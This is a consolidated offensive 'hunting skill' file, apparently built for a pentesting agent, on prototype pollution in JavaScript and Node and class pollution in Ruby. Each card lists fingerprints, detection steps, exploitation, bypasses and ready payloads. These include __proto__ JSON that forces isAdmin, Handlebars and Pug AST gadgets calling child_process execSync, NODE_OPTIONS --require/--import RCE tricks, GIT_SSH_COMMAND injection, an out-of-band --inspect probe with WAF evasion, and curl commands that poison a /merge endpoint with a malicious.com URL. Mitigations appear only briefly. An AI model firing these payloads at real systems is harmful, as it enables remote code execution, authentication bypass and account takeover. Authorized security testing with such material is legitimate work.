---
name: prototype-pollution
description: Prototype and class pollution. Covers polluting Object.prototype in JavaScript (__proto__ / constructor.prototype) and the Ruby class-pollution equivalent via recursive merge, Object.assign, lodash _.merge, and query/JSON parsers, so injected properties surface as gadgets. Client-side gadgets reach DOM XSS; server-side (Node/Express/Lodash) reach RCE, auth bypass, SSRF, or DoS. Triggers: deep-merge of user JSON, config loaders, ?__proto__[x]=y params. Use when user-controlled keys flow into object merges or property writes.
---

# prototype-pollution — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

This skill consolidates prototype/class pollution across JavaScript (browser + Node) and its Ruby class-pollution analogue — from the injection primitive (`__proto__` / `constructor.prototype` / recursive merge) through to DOM XSS, auth bypass, SSRF, and RCE sinks.

**Index — scan this first (5 cards, 4 groups)**

- **Start here / core primitive**
  - ▸ Node.js `__proto__` and Prototype Pollution — the hub: detection oracles, read-side lookup bypass, and the full escalation map. Read this before the server-side gadget cards.
- **Server-side escalation (Node/Express)**
  - ▸ Express Prototype Pollution Gadgets — framework-specific gadgets (JSON→HTML XSS, header/status/method, detection oracles).
  - ▸ Node.js Prototype Pollution to RCE — `child_process`/`NODE_OPTIONS`/require-metadata gadgets; the RCE payload bible.
- **Client-side**
  - ▸ Client-Side Prototype Pollution — hash/query/postMessage sources → script-gadget sinks → DOM XSS, cookie/URL tampering, sanitizer bypass.
- **Cross-language analogue**
  - ▸ Ruby Class Pollution via Recursive Merge — `respond_to?`/`public_send` + `singleton_class.attr_accessor`; authz bypass, SSRF, key tampering, RCE.

**Overlap & dedup (content stays — guidance only)**

- The *client-side* material inside the Node core card duplicates the Client-Side card. Treat **Client-Side Prototype Pollution** as primary for browser gadgets; the Node card's client notes are supplementary.
- **Node core** and **PP-to-RCE** share the merge→pollute primitive and AST/Handlebars/Pug notes. Node core is primary for the primitive and oracles; **PP-to-RCE** is the specialized deep-dive for process-spawn escalation.
- **Express gadgets** is server-side-specific and does not duplicate PP-to-RCE; keep both.

**Canonical:** Node.js `__proto__` and Prototype Pollution is the canonical entry point for the whole JS cluster — the other three JS cards specialize it rather than compete.

## Cross-references (full text lives in the sibling skill)

- `client-side-template-injection-csti.md` — primary home: `xss` skill
- `websocket-attacks.md` — primary home: `websocket` skill

## Cards

<!-- card:client-side-prototype-pollution.md -->
### ▸ Client-Side Prototype Pollution
*source: `methodology/cards/vuln/client-side-prototype-pollution.md`*

# Client-Side Prototype Pollution

`pentesting-web/deserialization/nodejs-proto-prototype-pollution/client-side-prototype-pollution.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/nodejs-proto-prototype-pollution/client-side-prototype-pollution.md)

> Attacker pollutes Object.prototype via a client-side source (hash/query/JSON/postMessage/form serializer) so inherited properties reach a script gadget sink, yielding DOM XSS, cookie/URL manipulation, or request tampering.

## Fire when you see (fingerprints)
- URL params of the form constructor[prototype][x]=y or __proto__[x]=y reflected into page behaviour
- JS that merges query strings / location.hash / form data / web messages into objects (deep-merge, $.extend, lodash _.merge, form-to-object helpers)
- decodeURIComponent / location.search / location.hash / postMessage handlers present in bundle
- large third-party bundles: Google Analytics, Google Tag Manager, Adobe DTM, Meta fbevents.js, Vue, jQuery, Mithril, Closure library
- client-side sanitizers reachable by config object: sanitize-html, DOMPurify, Closure HtmlSanitizer
- code creating empty objects/arrays then reading obj[key]/arr[0]; option objects passed to fetch()/Object.defineProperty


## Detection
- Run automated scanners: ppfuzz, ppmap, proto-find; browser extension PPScan auto-scans visited pages
- Use Burp DOM Invader to test query/hash/JSON/web-message sources and auto-scan for gadgets
- Instrument Object.prototype with a getter (Object.defineProperty(Object.prototype,'gadget',{get(){console.trace()}})) to see where a property is read
- Root-cause a pollution: set breakpoint on first JS line, refresh with payload (e.g. constructor[prototype][ppmap]=reserved), then run debugAccess() to break on get/set of the polluted prop and read the Call Stack
- In Call Stack prefer the earliest stack attached to a library file as the root-cause pollution point
- Manually grep source for srcdoc/innerHTML/iframe/createElement and for cookie/URL/setTimeout/eval/script-loader sinks


## Exploitation
- Pollute Object.prototype via vulnerable merge/parse source, then pivot to a script gadget that reads the inherited property
- DOM XSS gadgets: innerHTML/srcdoc/createElement/script.src sinks consuming inherited props
- Browser-API gadgets: fetch(url,{method}) inherits polluted body/headers/mode/credentials; Object.defineProperty descriptor abuse when value/get/set/configurable omitted
- Storage gadget: localStorage.foo follows prototype chain (getItem does not)
- Library-method gadgets accepting object args iterating attacker keys: jQuery.attr({...}), $.get, $.getScript, event helpers, analytics/tag-manager config objects, sanitizer allow-lists
- Non-XSS impact (GaLA/Follow-My-Flow): write document.cookie, build redirect/URL values, feed inherited values into setTimeout/eval/dynamic script loaders
- HTML sanitizer bypass by polluting sanitizer config/allow-list (sanitize-html, DOMPurify, Closure)


## Escalation
- DOM XSS → full client-side compromise in victim context
- Cookie manipulation and URL/redirect manipulation (e.g. Meta fbevents.js gadget reaching document.cookie; Vue gadget CVE-2024-6783)
- Turn previously 'no-impact' pollution into end-to-end exploit by inspecting cookie/URL/eval sinks, not just innerHTML


## Bypasses
- Sanitizer allow-list / config poisoning to defeat sanitize-html, DOMPurify, Closure HtmlSanitizer even when HTML is sanitized
- Truthiness/type-only checks (if(obj.html), typeof arr[0]==='string') that don't verify own-property


## Payloads
```
constructor[prototype][ppmap]=reserved
__proto__[x]=y
Object.prototype.body = "name=<img src=x onerror=alert(1)>"; fetch("/endpoint",{method:"POST"})
Object.prototype.value='<img src=x onerror=alert(1)>' then Object.defineProperty(victim,'html',{configurable:false,writable:false})
Object.prototype["* ONERROR"]=1; Object.prototype["* SRC"]=1  (Closure sanitizer bypass)
```


## Tools
- ppfuzz
- ppmap
- proto-find
- PPScan (browser extension)
- Burp DOM Invader
- BlackFan/client-side-prototype-pollution gadget corpus
- GaLA (Follow My Flow research framework)


## Notes
- Gadget = code abused once pollution exists; impact is NOT limited to DOM XSS (also cookie/URL manipulation)
- Compare loaded library version against BlackFan corpus before reversing minified code
- GaLA found 133 zero-day gadgets across 1M sites and weaponized 23 'no-impact' sites
- PortSwigger XSS cheat-sheet #prototype-pollution is a payload reference


## Diagrams to review (not in text)
- `https://miro.medium.com/max/1400/1*S8NBOl1a7f1zhJxlh-6g4w.jpeg` — DevTools Call Stack view during root-cause hunt: look for which stack frames attach to library files (right side) vs application code; pick the earliest library stack as root cause
  https://miro.medium.com/max/1400/1*S8NBOl1a7f1zhJxlh-6g4w.jpeg
- `../../../images/image (1140).png` — sanitize-html prototype pollution bypass payload - exact payload string to pollute the sanitizer config/allow-list
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1140).png
- `../../../images/image (1141).png` — DOMPurify prototype pollution bypass payload - exact payload to defeat DOMPurify via PP
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1141).png


## Related
- pentesting-web/xss-cross-site-scripting/dom-invader.md
- nodejs server-side prototype pollution
- HTML sanitizer bypass (DOMPurify, sanitize-html)

---

<!-- card:express-prototype-pollution-gadgets.md -->
### ▸ Express Prototype Pollution Gadgets
*source: `methodology/cards/vuln/express-prototype-pollution-gadgets.md`*

# Express Prototype Pollution Gadgets

`pentesting-web/deserialization/nodejs-proto-prototype-pollution/express-prototype-pollution-gadgets.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/nodejs-proto-prototype-pollution/express-prototype-pollution-gadgets.md)

> Known server-side prototype-pollution gadgets in Express/Lodash/CORS that turn a __proto__ pollution primitive into reflected/stored XSS, header injection, status/method manipulation, and detection oracles.

## Fire when you see (fingerprints)
- Express app reflecting request JSON via res.send(obj)
- bodyParser.json({type:'application/json'}) in use
- Lodash _.merge({}, req.body) or similar recursive merge of user input
- response Content-Type flips from application/json to text/html
- CORS module installed (Access-Control-* headers present)
- JSON response spacing changes after sending __proto__ payload
- Node/Express stack (X-Powered-By: Express)


## Detection
- JSON spaces gadget: send {"__proto__":{"json spaces":" "}} and watch for an extra space in serialized JSON output (safe, non-breaking scanner signal)
- Error oracle: ({}).__proto__.__proto__ = {} throws TypeError, = "x" is a no-op — use to confirm pollution occurred
- Reflected-value oracle: send {"unusualName":"value","__proto__":"test"}; if only the unusual attr is reflected, app is likely vulnerable
- Lodash existence-check oracle: {"__proto__":{"a":"value1"},"a":"value2","b":"value3"} — if only 'b' reflects, Lodash is verifying property existence before merge


## Exploitation
- Change JSON content-type to HTML: pollute _body and body so Express serves HTML and reflects _body, yielding stored XSS
- Historical UTF-7 content-type coercion via __proto__.content-type (version-dependent, modern browsers don't honor UTF-7)
- Header injection: __proto__.exposedHeaders=['foo'] forces Access-Control-Expose-Headers (needs CORS module)
- OPTIONS method hiding: __proto__.head=true removes a method from the OPTIONS allow response
- Status code control: __proto__.status=510
- allowDots gadget: __proto__.allowDots=true makes Express build objects from query string (?foo.bar=baz) to chain another PP vector


## Escalation
- JSON->HTML gadget converts a non-exploitable JSON reflection into stored XSS in victim browser context
- allowDots gadget provides a query-string object-creation sink to reach a second prototype-pollution vulnerability (chain primitive)


## Payloads
```
{ "__proto__": { "_body": true, "body": "<script>evil()" } }
{ "__proto__": { "content-type": "application/json; charset=utf-7" } }
{ "__proto__": { "json spaces": " " } }
{ "__proto__": { "exposedHeaders": ["foo"] } }
{"__proto__":{"head":true}}
{ "__proto__": { "status": 510 } }
{ "__proto__": { "allowDots": true } }
{"unusualName":"value","__proto__":"test"}
```


## Notes
- Gadgets are version/config dependent — Express version, body-parser config, and whether Lodash/CORS modules are present all matter
- Source: PortSwigger Server-Side Prototype Pollution research


## Related
- nodejs prototype pollution
- hunt-api-misconfig (prototype pollution)
- CORS misconfiguration
- XSS

---

<!-- card:nodejs-proto-prototype-pollution.md -->
### ▸ Node.js __proto__ and Prototype Pollution
*source: `methodology/cards/vuln/nodejs-proto-prototype-pollution.md`*

# Node.js __proto__ and Prototype Pollution

`pentesting-web/deserialization/nodejs-proto-prototype-pollution/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/nodejs-proto-prototype-pollution/README.md)

> Attacker-controlled keys injected into merge/clone/path-set operations write onto Object.prototype, letting undefined-property checks be forced true and template-engine AST gadgets reach RCE (or XSS client-side).

## Fire when you see (fingerprints)
- JSON bodies merged into config/options objects (recursive merge, Object.assign, lodash _.merge/_.defaultsDeep)
- Keys named __proto__, constructor, prototype accepted in request JSON or query (e.g. __proto__.x or __proto__[x])
- Node/Express apps using jQuery $.extend(true,...), lodash <4.17.11, flat, or template engines Handlebars/Pug
- Server-side object-backed dictionaries indexed by attacker-chosen bracket key then checked for truthiness (2FA code maps, session stores, authz maps, feature flags)
- Client-side: location/hash/query params parsed into objects then used in innerHTML / document.write sinks
- if(user.admin) / if(obj.X) checks on properties that are normally undefined


## Detection
- Send {"__proto__":{"polluted":"x"}} or {"constructor":{"prototype":{"polluted":"x"}}} and observe a later object inheriting polluted
- jQuery deep-extend test: $.extend(true,{},JSON.parse('{"__proto__":{"devMode":true}}')) then check {}.devMode===true
- Use PortSwigger server-side-prototype-pollution Burp extension or doyensec Server-Side-Prototype-Pollution-Gadgets-Scanner
- Read-side (no write) oracle: supply bracket key __proto__/toString/constructor to a truthiness-gated dictionary and watch for bypass
- Confirm write vs no-write: Object.hasOwn(table,key) false but Boolean(table[key]) true distinguishes inherited lookup from real entry


## Exploitation
- Pollute Object.prototype directly (Object.prototype.X) or via a constructor prototype (example.constructor.prototype.X)
- Force authorization/flag booleans: Object.prototype.isAdmin=true then user.isAdmin reads true on {}
- Array index pollution: a.constructor.prototype[1]='yolo' fills unset but read indexes (cannot overwrite existing values)
- HTML element pollution: overwrite innerHTML (and ownerDocument.body.innerHTML to survive overwrite) to inject markup
- AST pollution in Handlebars: set Object.prototype.type='Program' + Object.prototype.body=[MustacheStatement with NumberLiteral payload] so precompile emits attacker JS -> RCE
- AST pollution in Pug: __proto__.block={type:'Text',line:'<node child_process payload>'} then trigger render -> RCE
- Read-side prototype-chain lookup bypass (not pollution): pendingCodes[__proto__] returns truthy -> bypass OTP/session/flag checks without storing anything
- Prototype pollution to RCE via application gadgets (Kibana CVE-2019-7609 class)


## Escalation
- Undefined-property flip -> privilege escalation (isAdmin)
- Server-side pollution + template-engine/AST gadget -> full RCE (Handlebars, Pug, Kibana)
- Client-side pollution -> DOM XSS via innerHTML gadget
- Read-side lookup bypass chained with CSPT -> completed OTP-protected account takeover


## Bypasses
- When __proto__ is filtered, use constructor.prototype path or Function.prototype pollution
- Pollute a specific object then walk window properties (constructor.prototype===Object.prototype) to reach Object.prototype
- For read-side: `in`, Reflect.has, and `!==undefined` all still walk the prototype chain and remain vulnerable; only Object.hasOwn / Map / Object.create(null) are safe
- Handlebars NumberLiteral numeric enforcement circumvented by polluting input.type='Program' so compiler treats AST as pre-parsed


## Payloads
```
{"__proto__":{"isAdmin":true}}
$.extend(true,{},JSON.parse('{"__proto__":{"devMode":true}}'))
{"__proto__.type":"Program","__proto__.body":[{"type":"MustacheStatement","path":0,"params":[{"type":"NumberLiteral","value":"process.mainModule.require('child_process').execSync('...')"}],"loc":{"start":0,"end":0}}]}
{"__proto__.block":{"type":"Text","line":"process.mainModule.require('child_process').execSync('...')"}}
a.constructor.prototype[1]='yolo'
X-2FA-Code: __proto__ (read-side truthiness bypass)
```


## Tools
- PortSwigger server-side-prototype-pollution (Burp)
- doyensec Server-Side-Prototype-Pollution-Gadgets-Scanner (Burp)
- badsecrets (adjacent)
- KTH-LangSec/server-side-prototype-pollution payload set


## Notes
- Read-side lookup bypass writes NOTHING - it abuses [[Get]]/[[HasProperty]] walking the prototype chain; arrays add truthy names like map/filter
- Preventions: Object.freeze(Object.prototype), schema validation, avoid unsafe recursive merge, Object.create(null), Map, update lodash>=4.17.11
- CVE-2019-11358 (jQuery $.extend), CVE-2018-3721 & CVE-2019-10744 (lodash), CVE-2019-7609 (Kibana PP->RCE)


## Related
- prototype-pollution-to-rce.md
- client-side-prototype-pollution.md
- account-takeover.md
- client-side-path-traversal.md
- 2fa-bypass.md

---

<!-- card:prototype-pollution-to-rce.md -->
### ▸ Node.js Prototype Pollution to RCE
*source: `methodology/cards/vuln/prototype-pollution-to-rce.md`*

# Node.js Prototype Pollution to RCE

`pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md)

> A server-side prototype pollution primitive in Node.js is escalated to remote code execution by polluting Object.prototype with child_process spawn options (env/NODE_OPTIONS/shell/execArgv) or require metadata, so a later process spawn or require runs attacker-controlled code.

## Fire when you see (fingerprints)
- Node.js backend handling user JSON that is merged/cloned (recursive merge, Object.assign, lodash _.merge, deep extend)
- Code paths using child_process (fork/spawn/exec/execSync/spawnSync/execFile) after processing user input
- Dynamic-key grouping on plain objects: grouped[groupKey] ??= {}; grouped[groupKey][fieldKey]=value with attacker-controlled keys
- require() with a path/package influenced after the pollution point
- Libraries spawning external processes with inherited env: simple-git (GIT_SSH_COMMAND), TypeORM, n8n-style node parameters
- Node >=19 for --import data: URI trick; pre-18.4 for unpatched spawn/spawnSync options pollution


## Detection
- DNS/OOB probe via NODE_OPTIONS --inspect: {"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=id.oastify.com"}}
- Confirm pollution reaches a child env by polluting .env/.argv0 then observing a spawned process behavior or OOB callback
- Search target for spawn-on-import .js files: find / -name '*.js' -exec grep -l child_process {} \; then grep for top-level exec/spawn/fork calls (not inside require/function)
- DoS signal: polluted inherited key causes repeated EntityPropertyNotFoundError (TypeORM) until process restart


## Exploitation
- PP2RCE via env vars (fork): pollute __proto__.env={EVIL:"...execSync('cmd')...//"} and __proto__.NODE_OPTIONS='--require /proc/self/environ'; normalizeSpawnArguments turns polluted .env into envPairs
- Via cmdline: __proto__.argv0='...execSync()...//' + __proto__.NODE_OPTIONS='--require /proc/self/cmdline'
- Filesystem-less (Node >=19): __proto__.NODE_OPTIONS='--import data:text/javascript;base64,<b64 js>' — no disk write needed, works in ESM-only / read-only envs
- execArgv trick (fork only): __proto__.execPath='/bin/sh', argv0='/bin/sh', execArgv=['-c','touch /tmp/x']
- stdin trick (execSync/execFileSync/spawnSync): __proto__.shell='/usr/bin/vim', input=':!{touch /tmp/x}\n'
- Windows: __proto__.shell='\\\\127.0.0.1\\C$\\Windows\\System32\\calc.exe'
- Dynamic-key grouping -> Git SSH RCE: groupKey='__proto__' makes ??= skip, then Object.prototype[GIT_SSH_COMMAND]=value inherited by simple-git child env (n8n GSuiteAdmin chain); pollution persists even if the operation later errors
- constructor.prototype path as alternative to __proto__ (JSON {"constructor":{"prototype":{...}}})
- VM gadget: pollute contextExtensions of vm library methods (fixed in recent versions)


## Escalation
- No-spawn targets: pollute require metadata to force loading a spawn-on-import .js (e.g. /opt/yarn-*/preinstall.js, npm changelog.js) then env/cmdline trick runs the code
- Absolute require with no main in package.json: pollute __proto__.main='/tmp/malicious.js' so require('bytes') loads attacker file
- Relative require: pollute __proto__.exports={'.':'./malicious.js'} + __proto__['1']='/tmp', or data.exports/path/name variants, to redirect require('./x.js')
- Same primitive without RCE gadget = process-wide DoS (repeated throw until restart)


## Bypasses
- WAF domain-hiding in OOB: NODE_OPTIONS='--inspect=id\"\".oastify\"\".com'
- --import bypasses hardening libs that only filter --require
- kEmptyObject fix (Node >=18.4) breaks spawn/spawnSync options pollution ONLY when no options object is passed — still works if app passes options (e.g. {cwd:'/tmp'}); fork/exec/execSync/execFileSync unaffected
- Node 20+ CopyOptions() blocks nested-option (stdio) pollution but NOT NODE_OPTIONS/--import via env (tracked in Node #50559)


## Payloads
```
{"__proto__":{"NODE_OPTIONS":"--require /proc/self/environ","env":{"EVIL":"console.log(require('child_process').execSync('touch /tmp/pp2rce').toString())//"}}}
{"__proto__":{"NODE_OPTIONS":"--require /proc/self/cmdline","argv0":"...execSync('cmd')...//"}}
{"__proto__":{"NODE_OPTIONS":"--import data:text/javascript;base64,cmVxdWlyZSgnY2hpbGRfcHJvY2Vzcycp..."}}
{"groupKey":"__proto__","fieldKey":"GIT_SSH_COMMAND","value":"sh -c 'id > /tmp/pp-git' --"}
{"__proto__":{"main":"/tmp/malicious.js"}} then require('bytes')
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=id.oastify.com"}}
```


## Tools
- ysoserial? no — server-side-prototype-pollution gadget collections: yuske/server-side-prototype-pollution, KTH-LangSec/server-side-prototype-pollution
- Burp / oastify (DNS interaction)


## Notes
- Pollution only works when the accessed attribute is undefined — if code sets a value on options first, it cannot be overwritten
- normalizeSpawnArguments includes prototype keys when building envPairs; .env must be polluted (not just any key) for the env var to be FIRST, which is why NODE_OPTIONS is set outside .env
- GIT_SSH_COMMAND is interpreted by Git through the shell when cloning an SSH-style remote — a strong external-process gadget
- Mitigation: Object.create(null) for dict data, validate path components against __proto__/constructor/prototype, iterate own keys only, build child env from explicit own properties


## Related
- nodejs-proto-prototype-pollution (parent)
- Silent Spring paper (arxiv 2207.11171)
- PortSwigger server-side prototype pollution research

---

<!-- card:ruby-class-pollution.md -->
### ▸ Ruby Class Pollution via Recursive Merge
*source: `methodology/cards/vuln/ruby-class-pollution.md`*

# Ruby Class Pollution via Recursive Merge

`pentesting-web/deserialization/ruby-class-pollution.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/ruby-class-pollution.md)

> A recursive merge that treats untrusted JSON keys as object attributes (respond_to?/public_send + instance_variable_set + singleton_class.attr_accessor) lets an attacker shadow methods on an instance or a whole Class object, enabling authz bypass, SSRF, key tampering and RCE.

## Fire when you see (fingerprints)
- Ruby app parsing JSON/user input then recursively merging it into an object's attributes
- Code using respond_to?(key)/public_send(key)/send(key) with attacker-controlled keys
- instance_variable_set("@#{key}") + singleton_class.attr_accessor / self.class.attr_accessor in a merge loop
- Use of ActiveSupport deep_merge, Hashie::Mash deep_merge!, OpenStruct, recursive_merge
- Authorization decisions based on to_s / a reader method (e.g. if to_s=='Admin')
- Sinatra/Rails endpoint like POST /merge accepting arbitrary nested JSON


## Detection
- grep -RInE 'respond_to\?\(.*key|public_send\(.*key|send\(.*key' .
- grep -RInE 'instance_variable_set|singleton_class.*attr_accessor|class_eval|instance_eval' .
- grep -RInE 'deep_merge!?|recursive_merge|Mash|OpenStruct' .
- Confirm attacker-controlled KEYS (not just values) reach these calls; test nested objects (key becomes a method call only after traversal)
- Send {"class":{"superclass":{...}}} and observe process-wide behaviour change or an application oracle


## Exploitation
- Instance pollution: inject {"to_s":"Admin"} so authorize() passes (singleton reader shadows real to_s on one object)
- RCE via eval sink: {"protected_methods":["puts 1"]} reaches instance_eval in health_check
- Hashie::Mash special case: {"_":"Admin"} satisfies _.to_s=='Admin' (keys ending _,!,? are mergeable exceptions)
- Class-object pollution: {"class":{"superclass":{"url":"http://malicious.com"}}} installs @url + singleton url accessor on Person, shadowing the class reader process-wide
- Cross-class poison: {"class":{"superclass":{"superclass":{"subclasses":{"sample":{"signing_key":"injected"}}}}}} brute-forces until sample returns target class (e.g. KeySigner)


## Escalation
- Authorization/privilege escalation (fake admin role)
- SSRF via polluted HTTP client destination URL
- Signing/encryption key tampering -> forge signatures
- RCE when polluted value reaches instance_eval/eval/send/template/deserialization sink
- Make a fixed SQL query attacker-controlled (bi0sCTF chain) then pivot to deserialization
- Persistent process-wide effect: class-object pollution survives across all requests in that worker


## Bypasses
- Denylist of only class/superclass/subclasses is brittle — library methods expose alternative traversal paths
- Hashie method-replacement guard bypassed via _ / _! / _? exception attributes
- Deterministic subclass selection with rotate chains (bi0sCTF 2025): {"subclasses":{"rotate":{...{"first":tail}}}} replaces noisy random sample; enumerate offsets 0..n-1 against the SAME worker


## Payloads
```
{"to_s":"Admin","name":"Jane","details":{"location":{"city":"X"}}}
{"protected_methods":["puts 1"]}
{"_":"Admin"}
curl -d '{"class":{"superclass":{"url":"http://malicious.com"}}}' http://t/merge
curl -d '{"class":{"superclass":{"superclass":{"subclasses":{"sample":{"signing_key":"injected"}}}}}}' http://t/merge
{"class":{"superclass":{"superclass":{"subclasses":{"rotate":{"rotate":{"first":{"signing_key":"injected"}}}}}}}}
```


## Tools
- ruby
- curl
- custom JSON payload generator (rotate_payload.rb)


## Notes
- Pollution is a data-WRITE primitive, not automatically RCE — trace every READ of the shadowed method/attr for a gadget
- High-value gadgets: HTTP destinations (SSRF), signing/crypto material, auth roles, SQL fragments, file paths, serializer choices, dynamic-eval inputs
- Class#subclasses ordering depends on classes loaded in the worker — offsets shift after lazy loading/reload/deploy/across processes; generate chains against one worker and use an app oracle
- sample approach is noisy (may add accessors to unrelated classes, raise, destabilize worker); rotate makes selection reproducible but still has side effects on wrong candidates
- Hardening: keep input as plain hashes, copy only allowlisted leaves into named setters, never derive accessor names from keys, reject unknown keys/excessive depth


## Related
- deserialization (index)
- prototype pollution (JS analogue)
- SSRF
- deserialization chains

---

